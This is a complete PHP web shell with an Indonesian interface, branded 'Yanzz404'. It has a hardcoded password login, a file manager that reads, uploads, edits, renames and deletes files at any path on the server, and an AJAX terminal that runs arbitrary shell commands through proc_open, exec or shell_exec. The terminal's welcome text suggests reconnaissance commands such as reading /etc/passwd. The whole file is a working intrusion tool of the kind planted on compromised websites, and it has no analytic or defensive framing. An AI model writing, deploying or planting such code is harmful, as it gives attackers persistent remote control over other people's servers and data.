<?php
// ================== LOGIN SESSION ==================
session_start();

// Ganti kredensial sesuai keinginan
$AUTH_USER = 'admin';
$AUTH_PASS = 'Yanzz404';

// Proses logout
if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
    exit;
}

// Proses login
$login_error = '';
if (isset($_POST['do_login'])) {
    $u = isset($_POST['username']) ? trim($_POST['username']) : '';
    $p = isset($_POST['password']) ? trim($_POST['password']) : '';
    if ($u === $AUTH_USER && $p === $AUTH_PASS) {
        $_SESSION['logged_in'] = true;
        $_SESSION['user'] = $u;
        header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
        exit;
    } else {
        $login_error = 'Username atau password salah!';
    }
}

// Cek login
if (empty($_SESSION['logged_in'])) {
    ?>
    <!DOCTYPE html>
    <html lang="id">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Login — Yanzz404</title>
        <link href="https://fonts.googleapis.com/css2?family=Cuprum:ital@1&family=Rowdies&display=swap" rel="stylesheet">
        <style>
            * { box-sizing: border-box; margin: 0; padding: 0; }
            body {
                background: #0b1220;
                color: #e5e7eb;
                font-family: 'Cuprum', sans-serif;
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
                padding: 20px;
            }
            .login-box {
                background: rgba(31,41,55,0.5);
                border: 1px solid #374151;
                border-radius: 14px;
                padding: 36px 30px;
                width: 100%;
                max-width: 400px;
                box-shadow: 0 20px 60px rgba(0,0,0,0.6);
                backdrop-filter: blur(8px);
            }
            .login-box h1 {
                font-family: 'Rowdies', cursive;
                font-size: 24px;
                color: #3b82f6;
                text-align: center;
                margin-bottom: 8px;
                text-shadow: 0 0 12px rgba(59,130,246,0.6);
                letter-spacing: 1px;
            }
            .login-box .subtitle {
                text-align: center;
                font-size: 13px;
                color: #6b7280;
                margin-bottom: 28px;
            }
            .field { margin-bottom: 16px; }
            .field label {
                display: block;
                font-size: 13px;
                color: #9ca3af;
                margin-bottom: 6px;
            }
            .field input {
                width: 100%;
                background: #0a0e17;
                border: 1px solid #374151;
                border-radius: 8px;
                padding: 12px 14px;
                color: #d1d5db;
                font-family: 'JetBrains Mono', monospace;
                font-size: 14px;
                outline: none;
                transition: 0.2s;
            }
            .field input:focus {
                border-color: #3b82f6;
                box-shadow: 0 0 0 3px rgba(59,130,246,0.15);
            }
            .login-btn {
                width: 100%;
                background: #2563eb;
                border: none;
                padding: 12px;
                border-radius: 8px;
                color: #fff;
                font-family: 'Cuprum', sans-serif;
                font-size: 15px;
                font-weight: 700;
                cursor: pointer;
                transition: 0.2s;
                margin-top: 8px;
            }
            .login-btn:hover { background: #1d4ed8; transform: translateY(-1px); }
            .error {
                background: rgba(239,68,68,0.15);
                border: 1px solid #ef4444;
                color: #fca5a5;
                padding: 10px 14px;
                border-radius: 8px;
                font-size: 13px;
                margin-bottom: 18px;
                text-align: center;
            }
            .footer {
                text-align: center;
                margin-top: 20px;
                font-size: 11px;
                color: #4b5563;
            }
        </style>
    </head>
    <body>
        <div class="login-box">
            <h1>⚡ YANZ GORENG GORENG</h1>
            <div class="subtitle">Login untuk melanjutkan</div>

            <?php if (!empty($login_error)): ?>
                <div class="error"><?= htmlspecialchars($login_error) ?></div>
            <?php endif; ?>

            <form method="post" autocomplete="off">
                <div class="field">
                    <label>👤 Username</label>
                    <input type="text" name="username" required autofocus>
                </div>
                <div class="field">
                    <label>🔒 Password</label>
                    <input type="password" name="password" required>
                </div>
                <button type="submit" name="do_login" value="1" class="login-btn">Login</button>
            </form>

            <div class="footer">© <?= date('Y') ?> Yanzz404</div>
        </div>
    </body>
    </html>
    <?php
    exit;
}

// ================== ERROR HANDLING ==================
error_reporting(E_ALL);
ini_set('display_errors', 0);
ini_set('log_errors', 1);

// ================== KONFIGURASI ==================
$default_dir = getcwd();
$dir = isset($_GET['dir']) ? $_GET['dir'] : $default_dir;
$dir = str_replace("\\", "/", $dir);

if (!is_dir($dir)) {
    $dir = $default_dir;
}

// ================== TERMINAL FUNCTION ==================
function executeCommand($cmd, $cwd) {
    if (!is_dir($cwd)) {
        return ['output' => "ERROR: Directory not found: " . $cwd, 'code' => 1];
    }
    if (trim($cmd) === '') {
        return ['output' => "Command kosong.", 'code' => 1];
    }

    $output_text = '';
    $return_code = 0;

    // Method 1: proc_open
    if (function_exists('proc_open')) {
        $descriptorspec = [
            0 => ["pipe", "r"],
            1 => ["pipe", "w"],
            2 => ["pipe", "w"]
        ];
        $process = @proc_open($cmd, $descriptorspec, $pipes, $cwd);
        if (is_resource($process)) {
            stream_set_blocking($pipes[1], false);
            stream_set_blocking($pipes[2], false);

            $start = time();
            $stdout = '';
            $stderr = '';
            $timeout = 15;

            while (true) {
                $status = proc_get_status($process);
                $stdout .= stream_get_contents($pipes[1]);
                $stderr .= stream_get_contents($pipes[2]);

                if (!$status['running']) break;
                if ((time() - $start) > $timeout) {
                    proc_terminate($process, 9);
                    $stderr .= "\n[TIMEOUT: command dihentikan setelah {$timeout} detik]";
                    break;
                }
                usleep(100000);
            }

            $stdout .= stream_get_contents($pipes[1]);
            $stderr .= stream_get_contents($pipes[2]);

            fclose($pipes[0]); fclose($pipes[1]); fclose($pipes[2]);
            $return_code = proc_close($process);
            $output_text = $stdout . $stderr;

            if (!empty(trim($output_text))) {
                return ['output' => trim($output_text), 'code' => $return_code];
            }
            return ['output' => "(perintah selesai tanpa output, exit code: {$return_code})", 'code' => $return_code];
        }
    }

    // Method 2: exec
    if (function_exists('exec')) {
        $output = [];
        $full_cmd = $cmd . ' 2>&1';
        @exec($full_cmd, $output, $return_code);
        $output_text = implode("\n", $output);
        if (!empty($output_text)) {
            return ['output' => trim($output_text), 'code' => $return_code];
        }
    }

    // Method 3: shell_exec
    if (function_exists('shell_exec')) {
        $output_text = @shell_exec($cmd . ' 2>&1');
        if ($output_text !== null) {
            return ['output' => trim($output_text), 'code' => 0];
        }
    }

    return ['output' => "Cannot execute command. (proc_open, exec, shell_exec disabled)", 'code' => 1];
}

// ================== AJAX TERMINAL HANDLER ==================
if (isset($_POST['ajax_terminal']) && $_POST['ajax_terminal'] == '1') {
    while (ob_get_level()) { ob_end_clean(); }
    header('Content-Type: application/json; charset=utf-8');

    $cmd = isset($_POST['cmd']) ? (string)$_POST['cmd'] : '';
    $cwd = isset($_POST['cwd']) ? (string)$_POST['cwd'] : $default_dir;
    $cwd = str_replace("\\", "/", $cwd);
    if (!is_dir($cwd)) {
        $cwd = $default_dir;
    }

    try {
        $result = executeCommand($cmd, $cwd);
        $output = $result['output'];

        if (!mb_check_encoding($output, 'UTF-8')) {
            $output = mb_convert_encoding($output, 'UTF-8', 'UTF-8');
        }
        $output = preg_replace('/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/u', '', $output);

        echo json_encode([
            'output' => $output,
            'code'   => (int)$result['code']
        ], JSON_UNESCAPED_UNICODE | JSON_PARTIAL_OUTPUT_ON_ERROR);
    } catch (Throwable $e) {
        echo json_encode([
            'output' => 'PHP Exception: ' . $e->getMessage(),
            'code'   => 1
        ]);
    }
    exit;
}

// ================== HANDLE UPLOAD ==================
if (isset($_POST['submit']) && isset($_FILES['upload'])) {
    $namafile = $_FILES['upload']['name'];
    $tempatfile = $_FILES['upload']['tmp_name'];
    if (move_uploaded_file($tempatfile, $dir . '/' . $namafile)) {
        echo "<script>alert('File berhasil diupload!');</script>";
    }
}

// ================== HANDLE DELETE ==================
if (isset($_GET['delete'])) {
    if (is_file($_GET['delete']) && unlink($_GET['delete'])) {
        echo "<script>alert('File dihapus!');window.location='?dir=" . urlencode($dir) . "';</script>";
    }
}

// ================== HANDLE EDIT ==================
if (isset($_POST['edit']) && isset($_POST['object'])) {
    $data = fopen($_POST["object"], 'w');
    if (fwrite($data, $_POST['edit'])) {
        fclose($data);
        echo '<script>alert("Berhasil diedit!");window.location="?dir=' . urlencode($dir) . '";</script>';
    }
}

// ================== HANDLE RENAME ==================
if (isset($_GET['rename']) && isset($_POST['newname'])) {
    if (rename($_GET['rename'], $dir . '/' . $_POST['newname'])) {
        echo '<script>alert("Rename berhasil!");window.location="?dir=' . urlencode($dir) . '";</script>';
    }
}

// ================== TAB CONTROL ==================
$active_tab = isset($_GET['tab']) ? $_GET['tab'] : 'files';
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Yanzz404</title>
    <link href="https://fonts.googleapis.com/css2?family=Cuprum:ital@1&family=Rowdies&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            background: #0b1220;
            color: #e5e7eb;
            font-family: 'Cuprum', sans-serif;
            min-height: 100vh;
        }

        /* ============= SIDEBAR ============= */
        .sidebar {
            position: fixed;
            left: 0; top: 0;
            width: 250px; height: 100vh;
            background: #111827;
            border-right: 1px solid #374151;
            padding: 24px 16px;
            overflow-y: auto;
            z-index: 50;
        }
        .sidebar h1 {
            font-family: 'Rowdies', cursive;
            font-size: 20px;
            color: #3b82f6;
            margin-bottom: 28px;
            text-align: center;
            text-shadow: 0 0 12px rgba(59,130,246,0.6);
            letter-spacing: 1px;
            line-height: 1.3;
        }
        .nav-item {
            display: flex;
            align-items: center;
            gap: 12px;
            padding: 11px 14px;
            border-radius: 8px;
            color: #9ca3af;
            text-decoration: none;
            font-size: 14px;
            margin-bottom: 6px;
            transition: all 0.2s;
        }
        .nav-item:hover { background: rgba(59,130,246,0.1); color: #e5e7eb; }
        .nav-item.active { background: #1e293b; color: #3b82f6; }
        .nav-item .icon { font-size: 18px; }
        .nav-item.logout { color: #ef4444; }
        .nav-item.logout:hover { background: rgba(239,68,68,0.1); }
        .divider { height: 1px; background: #374151; margin: 16px 0; }
        .user-badge {
            background: rgba(59,130,246,0.1);
            border: 1px solid #3b82f6;
            border-radius: 8px;
            padding: 10px;
            text-align: center;
            font-size: 12px;
            color: #60a5fa;
            margin-bottom: 16px;
        }

        /* ============= MAIN ============= */
        .main { margin-left: 250px; padding: 28px; min-height: 100vh; }

        /* ============= PANEL ============= */
        .panel {
            background: rgba(31,41,55,0.4);
            border: 1px solid #374151;
            border-radius: 12px;
            padding: 20px;
            margin-bottom: 20px;
        }

        /* ============= BREADCRUMB ============= */
        .breadcrumb {
            display: flex;
            align-items: center;
            gap: 8px;
            flex-wrap: wrap;
            background: rgba(31,41,55,0.4);
            border: 1px solid #374151;
            border-radius: 8px;
            padding: 12px 18px;
            font-size: 14px;
            margin-bottom: 20px;
        }
        .breadcrumb a { color: #3b82f6; text-decoration: none; }
        .breadcrumb a:hover { color: #60a5fa; text-decoration: underline; }
        .breadcrumb span { color: #6b7280; }

        /* ============= BUTTONS ============= */
        .btn {
            background: #2563eb;
            border: none;
            padding: 9px 22px;
            border-radius: 6px;
            color: #fff;
            cursor: pointer;
            font-size: 14px;
            font-weight: 600;
            transition: all 0.2s;
            font-family: 'Cuprum', sans-serif;
        }
        .btn:hover { background: #1d4ed8; transform: translateY(-1px); }
        .btn:disabled { background: #4b5563; cursor: not-allowed; transform: none; }
        .btn-secondary { background: #374151; }
        .btn-secondary:hover { background: #4b5563; }

        /* ============= UPLOAD ============= */
        .upload-form { display: flex; gap: 12px; align-items: center; flex-wrap: wrap; }
        input[type="file"] {
            background: #111827;
            border: 1px solid #374151;
            border-radius: 6px;
            padding: 8px 12px;
            color: #d1d5db;
            font-size: 13px;
            flex: 1;
            max-width: 400px;
        }

        /* ============= TABLE ============= */
        .file-table {
            width: 100%;
            border-collapse: collapse;
            background: rgba(31,41,55,0.2);
            border: 1px solid #374151;
            border-radius: 12px;
            overflow: hidden;
        }
        .file-table thead { background: rgba(31,41,55,0.6); }
        .file-table th {
            text-align: left;
            padding: 14px 16px;
            color: #3b82f6;
            font-size: 12px;
            text-transform: uppercase;
            letter-spacing: 1px;
            font-weight: 700;
            border-bottom: 1px solid #374151;
        }
        .file-table td {
            padding: 12px 16px;
            border-bottom: 1px solid #1f2937;
            font-size: 14px;
        }
        .file-table tr:last-child td { border-bottom: none; }
        .file-table tr:hover { background: rgba(59,130,246,0.05); }
        .file-table a { text-decoration: none; color: #3b82f6; transition: all 0.2s; }
        .file-table a:hover { color: #60a5fa; }
        .dir-link { color: #fbbf24 !important; font-weight: 500; }
        .dir-link:hover { color: #fcd34d !important; }

        .action-links { display: flex; gap: 8px; flex-wrap: wrap; }
        .action-links a {
            padding: 4px 10px;
            border-radius: 5px;
            font-size: 11px;
            background: #374151;
            transition: all 0.2s;
        }
        .action-links a.edit { color: #3b82f6; }
        .action-links a.edit:hover { background: #1e40af; color: #fff; }
        .action-links a.rename { color: #10b981; }
        .action-links a.rename:hover { background: #047857; color: #fff; }
        .action-links a.delete { color: #ef4444; }
        .action-links a.delete:hover { background: #991b1b; color: #fff; }

        .size-col { color: #9ca3af; font-size: 13px; }
        .perms-col { color: #6b7280; font-family: 'JetBrains Mono', monospace; font-size: 11px; }

        /* ============= TERMINAL ============= */
        .terminal-wrap {
            background: #0a0e17;
            border: 1px solid #374151;
            border-radius: 12px;
            overflow: hidden;
            box-shadow: 0 10px 40px rgba(0,0,0,0.5);
        }
        .terminal-header {
            background: #1f2937;
            padding: 12px 18px;
            border-bottom: 1px solid #374151;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .terminal-header-left { display: flex; align-items: center; gap: 10px; }
        .term-dots { display: flex; gap: 6px; margin-right: 12px; }
        .term-dot { width: 12px; height: 12px; border-radius: 50%; }
        .dot-red { background: #ff5f56; }
        .dot-yellow { background: #ffbd2e; }
        .dot-green { background: #27c93f; }
        .terminal-title {
            color: #10b981;
            font-family: 'JetBrains Mono', monospace;
            font-size: 13px;
            font-weight: 700;
        }
        .terminal-path {
            color: #9ca3af;
            font-size: 12px;
            font-family: 'JetBrains Mono', monospace;
            margin-left: 10px;
        }
        .btn-clear {
            background: #374151;
            border: none;
            padding: 5px 14px;
            border-radius: 6px;
            color: #d1d5db;
            cursor: pointer;
            font-size: 12px;
            font-family: 'Cuprum', sans-serif;
            transition: 0.2s;
        }
        .btn-clear:hover { background: #4b5563; }

        .terminal-body {
            background: #000;
            padding: 18px;
            font-family: 'JetBrains Mono', monospace;
            font-size: 13px;
            min-height: 420px;
            max-height: 520px;
            overflow-y: auto;
            color: #d1d5db;
            line-height: 1.6;
        }
        .terminal-body::-webkit-scrollbar { width: 8px; }
        .terminal-body::-webkit-scrollbar-track { background: #0a0e17; }
        .terminal-body::-webkit-scrollbar-thumb { background: #374151; border-radius: 4px; }
        .terminal-body::-webkit-scrollbar-thumb:hover { background: #4b5563; }

        .term-entry { margin-bottom: 14px; }
        .term-cmd-line { color: #10b981; font-weight: 700; margin-bottom: 4px; }
        .term-cmd-line::before { content: '$ '; color: #3b82f6; }
        .term-output { color: #d1d5db; white-space: pre-wrap; word-break: break-all; }
        .term-output.error { color: #ef4444; }
        .term-loading { color: #fbbf24; }

        .term-welcome { color: #6b7280; }
        .term-welcome .green { color: #10b981; }
        .term-welcome .dim { color: #4b5563; }

        .terminal-input-line {
            display: flex;
            align-items: center;
            gap: 10px;
            background: #111827;
            border: 1px solid #374151;
            border-radius: 8px;
            padding: 12px 16px;
        }
        .prompt {
            color: #10b981;
            font-family: 'JetBrains Mono', monospace;
            font-weight: 700;
            font-size: 14px;
        }
        .terminal-input {
            flex: 1;
            background: transparent;
            border: none;
            outline: none;
            color: #d1d5db;
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
        }
        .terminal-input::placeholder { color: #4b5563; }
        .terminal-input:disabled { opacity: 0.5; }

        /* ============= TEXTAREA ============= */
        textarea {
            width: 100%;
            min-height: 400px;
            padding: 16px;
            background: #0a0e17;
            color: #10b981;
            border: 1px solid #374151;
            border-radius: 8px;
            font-family: 'JetBrains Mono', monospace;
            font-size: 13px;
            resize: vertical;
            outline: none;
            line-height: 1.5;
        }
        textarea:focus { border-color: #3b82f6; box-shadow: 0 0 0 3px rgba(59,130,246,0.1); }

        .page-title {
            font-family: 'Rowdies', cursive;
            font-size: 22px;
            color: #3b82f6;
            margin-bottom: 20px;
            display: flex;
            align-items: center;
            gap: 10px;
        }

        @media (max-width: 768px) {
            .sidebar { width: 60px; padding: 20px 8px; }
            .sidebar h1 { font-size: 10px; }
            .nav-item span:not(.icon) { display: none; }
            .user-badge { display: none; }
            .main { margin-left: 60px; padding: 16px; }
        }
    </style>
</head>
<body>

<!-- ============= SIDEBAR ============= -->
<div class="sidebar">
    <h1>⚡ YANZ<br>GORENG<br>GORENG</h1>

    <div class="user-badge">👤 <?= htmlspecialchars($_SESSION['user'] ?? '') ?></div>

    <a href="?tab=files&dir=<?= urlencode($dir) ?>" class="nav-item <?= $active_tab == 'files' ? 'active' : '' ?>">
        <span class="icon">📁</span>
        <span>File Manager</span>
    </a>

    <a href="?tab=terminal&dir=<?= urlencode($dir) ?>" class="nav-item <?= $active_tab == 'terminal' ? 'active' : '' ?>">
        <span class="icon">🖥️</span>
        <span>Terminal</span>
    </a>

    <div class="divider"></div>

    <a href="?" class="nav-item">
        <span class="icon">🏠</span>
        <span>Home</span>
    </a>

    <a href="?logout=1" class="nav-item logout" onclick="return confirm('Yakin logout?')">
        <span class="icon">🚪</span>
        <span>Logout</span>
    </a>
</div>

<!-- ============= MAIN CONTENT ============= -->
<div class="main">

    <!-- ============= TERMINAL TAB ============= -->
    <?php if ($active_tab === 'terminal'): ?>
    <div class="terminal-wrap">
        <div class="terminal-header">
            <div class="terminal-header-left">
                <div class="term-dots">
                    <span class="term-dot dot-red"></span>
                    <span class="term-dot dot-yellow"></span>
                    <span class="term-dot dot-green"></span>
                </div>
                <span class="terminal-title">$></span>
                <span class="terminal-path"><?= htmlspecialchars($dir) ?></span>
            </div>
            <button type="button" class="btn-clear" onclick="clearTerm()">Clear</button>
        </div>

        <div class="terminal-body" id="termBody">
            <div class="term-welcome" id="termWelcome">
                <div class="green">╔══════════════════════════════════════════╗</div>
                <div class="green">║    YANZ GORENG GORENG - TERMINAL v1.0    ║</div>
                <div class="green">╚══════════════════════════════════════════╝</div>
                <br>
                <div>Welcome, <span class="green"><?= htmlspecialchars($_SESSION['user'] ?? '') ?></span>! Terminal siap digunakan.</div>
                <div class="dim" style="margin-top:8px;">Contoh: ls -la, pwd, whoami, id, uname -a, cat /etc/passwd</div>
                <div class="green" style="margin-top:12px;">✓ AJAX mode — halaman tidak akan reload/hang</div>
            </div>
        </div>

        <div style="padding: 16px 18px; background: #0a0e17;">
            <form id="termForm" onsubmit="return runCommand(event);">
                <div class="terminal-input-line">
                    <span class="prompt">$&gt;</span>
                    <input type="text"
                           name="cmd"
                           id="terminal_cmd"
                           class="terminal-input"
                           placeholder="Ketik perintah... (contoh: ls -la)"
                           autocomplete="off"
                           autofocus>
                    <button type="submit" class="btn" id="runBtn">Run</button>
                </div>
            </form>
            <div style="margin-top: 12px; text-align: center; font-size: 11px; color: #4b5563;">
                💡 Tips: <span style="color:#10b981;">ls -la</span> · <span style="color:#10b981;">pwd</span> · <span style="color:#10b981;">cat file.php</span> · <span style="color:#10b981;">php -v</span>
            </div>
        </div>
    </div>

    <script>
        const TERM_CWD = <?= json_encode($dir) ?>;
        const TERM_URL = window.location.pathname + window.location.search;

        function escapeHtml(s) {
            return String(s).replace(/[&<>"']/g, function(c) {
                return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c];
            });
        }

        function appendEntry(cmd, output, isError) {
            var body = document.getElementById('termBody');
            var welcome = document.getElementById('termWelcome');
            if (welcome) welcome.remove();

            var div = document.createElement('div');
            div.className = 'term-entry';
            div.innerHTML =
                '<div class="term-cmd-line">' + escapeHtml(cmd) + '</div>' +
                '<div class="term-output' + (isError ? ' error' : '') + '">' + escapeHtml(output) + '</div>';
            body.appendChild(div);
            body.scrollTop = body.scrollHeight;
        }

        function appendLoading(cmd) {
            var body = document.getElementById('termBody');
            var welcome = document.getElementById('termWelcome');
            if (welcome) welcome.remove();

            var div = document.createElement('div');
            div.className = 'term-entry';
            div.id = 'loadingEntry';
            div.innerHTML =
                '<div class="term-cmd-line">' + escapeHtml(cmd) + '</div>' +
                '<div class="term-output term-loading">⏳ Menjalankan perintah...</div>';
            body.appendChild(div);
            body.scrollTop = body.scrollHeight;
        }

        function removeLoading() {
            var el = document.getElementById('loadingEntry');
            if (el) el.remove();
        }

        function resetInput() {
            var input = document.getElementById('terminal_cmd');
            var btn = document.getElementById('runBtn');
            input.disabled = false;
            btn.disabled = false;
            btn.textContent = 'Run';
            input.focus();
        }

        function runCommand(e) {
            e.preventDefault();
            var input = document.getElementById('terminal_cmd');
            var btn = document.getElementById('runBtn');
            var cmd = input.value.trim();
            if (!cmd) return false;

            if (cmd === 'clear' || cmd === 'cls') {
                document.getElementById('termBody').innerHTML =
                    '<div class="term-welcome"><div class="green">Terminal cleared.</div></div>';
                input.value = '';
                return false;
            }

            appendLoading(cmd);
            input.value = '';
            input.disabled = true;
            btn.disabled = true;
            btn.textContent = '...';

            var startTime = Date.now();
            var timeoutId = setTimeout(function() {
                removeLoading();
                appendEntry(cmd, '[CLIENT TIMEOUT] Server tidak merespon dalam 30 detik.', true);
                resetInput();
            }, 30000);

            var fd = new FormData();
            fd.append('ajax_terminal', '1');
            fd.append('cmd', cmd);
            fd.append('cwd', TERM_CWD);

            fetch(TERM_URL, {
                method: 'POST',
                body: fd,
                credentials: 'same-origin'
            })
            .then(function(r) {
                return r.text().then(function(text) {
                    if (!r.ok) {
                        throw new Error('HTTP ' + r.status + '\n' + text.substring(0, 500));
                    }
                    try {
                        return JSON.parse(text);
                    } catch (err) {
                        throw new Error('Invalid JSON response:\n' + text.substring(0, 500));
                    }
                });
            })
            .then(function(data) {
                clearTimeout(timeoutId);
                removeLoading();
                var elapsed = ((Date.now() - startTime) / 1000).toFixed(2);
                var output = (data.output || '(no output)') + '\n\n[exit: ' + (data.code || 0) + ' | ' + elapsed + 's]';
                appendEntry(cmd, output, data.code !== 0);
                resetInput();
            })
            .catch(function(err) {
                clearTimeout(timeoutId);
                removeLoading();
                appendEntry(cmd, '[ERROR] ' + err.message, true);
                resetInput();
            });

            return false;
        }

        function clearTerm() {
            document.getElementById('termBody').innerHTML =
                '<div class="term-welcome"><div class="green">Terminal cleared.</div></div>';
            document.getElementById('terminal_cmd').focus();
        }

        window.addEventListener('load', function() {
            document.getElementById('terminal_cmd')?.focus();
        });
    </script>

    <!-- ============= EDIT FILE ============= -->
    <?php elseif (isset($_GET['ubah'])): ?>
    <div class="page-title">✏️ Edit File: <?= htmlspecialchars(basename($_GET['ubah'])) ?></div>
    <div class="panel">
        <a href="?tab=files&dir=<?= urlencode($dir) ?>" class="btn btn-secondary" style="text-decoration:none; display:inline-block; margin-bottom:16px;">← Back</a>
        <form method="post" action="">
            <input type="hidden" name="object" value="<?= htmlspecialchars($_GET['ubah']) ?>">
            <textarea name="edit"><?= htmlspecialchars(file_get_contents($_GET['ubah'])) ?></textarea>
            <div style="margin-top: 16px; text-align: center;">
                <button type="submit" name="go" value="Submit" class="btn">💾 Simpan</button>
            </div>
        </form>
    </div>

    <!-- ============= RENAME FILE ============= -->
    <?php elseif (isset($_GET['rename'])): ?>
    <div class="page-title">🔄 Rename File</div>
    <div class="panel" style="max-width: 500px;">
        <a href="?tab=files&dir=<?= urlencode($dir) ?>" class="btn btn-secondary" style="text-decoration:none; display:inline-block; margin-bottom:16px;">← Back</a>
        <form method="POST">
            <label style="display:block; font-size:13px; color:#9ca3af; margin-bottom:8px;">New Name:</label>
            <input name="newname" type="text" value="<?= htmlspecialchars($_GET['nama']) ?>"
                   style="width:100%; background:#111827; border:1px solid #374151; border-radius:8px; padding:12px; color:#d1d5db; font-family:'JetBrains Mono',monospace; font-size:14px; outline:none; margin-bottom:16px;">
            <input type="hidden" name="path" value="<?= htmlspecialchars($_GET['dir']) ?>">
            <input type="hidden" name="opt" value="rename">
            <button type="submit" class="btn">🔄 Rename</button>
        </form>
    </div>

    <!-- ============= BACA FILE ============= -->
    <?php elseif (isset($_GET['open'])): ?>
    <div class="page-title">📄 File: <?= htmlspecialchars(basename($_GET['open'])) ?></div>
    <div class="panel">
        <a href="?tab=files&dir=<?= urlencode($dir) ?>" class="btn btn-secondary" style="text-decoration:none; display:inline-block; margin-bottom:16px;">← Back</a>
        <textarea readonly><?= htmlspecialchars(file_get_contents($_GET['open'])) ?></textarea>
    </div>

    <!-- ============= FILE MANAGER ============= -->
    <?php else: ?>

    <div class="breadcrumb">
        <span>📂</span>
        <?php
        $dirs = explode("/", $dir);
        foreach ($dirs as $key => $value) {
            if ($value == "" && $key == 0) {
                echo '<a href="?dir=/&tab=files">/</a><span>/</span>';
                continue;
            }
            echo '<a href="?dir=';
            for ($i = 0; $i <= $key; $i++) {
                echo $dirs[$i];
                if ($key !== $i) echo "/";
            }
            echo '&tab=files">' . htmlspecialchars($value) . '</a>';
            if ($key !== count($dirs) - 1) echo '<span>/</span>';
        }
        ?>
    </div>

    <div class="panel">
        <form method="post" enctype="multipart/form-data" class="upload-form">
            <input type="file" name="upload">
            <input type="submit" name="submit" value="⬆ Upload" class="btn">
        </form>
    </div>

    <table class="file-table">
        <thead>
            <tr>
                <th>📁 Nama File / Folder</th>
                <th style="width:120px;">📦 Size</th>
                <th style="width:140px;">🔒 Perms</th>
                <th style="width:240px;">⚙ Action</th>
            </tr>
        </thead>
        <tbody>
            <?php
            $scan = scandir($dir);
            $file_count = 0;

            foreach ($scan as $directory) {
                if (!is_dir($dir . '/' . $directory) || $directory == '.' || $directory == '..') continue;
                $fullpath = $dir . '/' . $directory;
                $perms = substr(sprintf('%o', fileperms($fullpath)), -4);
                echo '<tr>
                    <td><a class="dir-link" href="?dir=' . urlencode($fullpath) . '&tab=files">📂 ' . htmlspecialchars($directory) . '</a></td>
                    <td class="size-col">DIR</td>
                    <td class="perms-col">' . $perms . '</td>
                    <td>NONE</td>
                </tr>';
            }

            foreach ($scan as $file) {
                if (!is_file($dir . '/' . $file)) continue;
                $file_count++;
                $fullpath = $dir . '/' . $file;
                $size = filesize($fullpath) / 1024;
                $size = round($size, 3);
                if ($size >= 1024) {
                    $size = round($size / 1024, 2) . ' MB';
                } else {
                    $size = $size . ' KB';
                }
                $perms = substr(sprintf('%o', fileperms($fullpath)), -4);

                echo '<tr>
                    <td><a href="?dir=' . urlencode($dir) . '&tab=files&open=' . urlencode($fullpath) . '">📄 ' . htmlspecialchars($file) . '</a></td>
                    <td class="size-col">' . $size . '</td>
                    <td class="perms-col">' . $perms . '</td>
                    <td>
                        <div class="action-links">
                            <a href="?dir=' . urlencode($dir) . '&tab=files&delete=' . urlencode($fullpath) . '" class="delete" onclick="return confirm(\'Yakin hapus ' . htmlspecialchars($file) . '?\')">🗑 Hapus</a>
                            <a href="?dir=' . urlencode($dir) . '&tab=files&ubah=' . urlencode($fullpath) . '" class="edit">✏ Edit</a>
                            <a href="?dir=' . urlencode($dir) . '&tab=files&rename=' . urlencode($fullpath) . '&nama=' . urlencode($file) . '" class="rename">🔄 Rename</a>
                        </div>
                    </td>
                </tr>';
            }
            ?>
        </tbody>
    </table>
    <div style="text-align:center; color:#4b5563; font-size:12px; margin-top:14px;">
        Total: <?= $file_count ?> file
    </div>

    <?php endif; ?>
</div>

</body>
</html>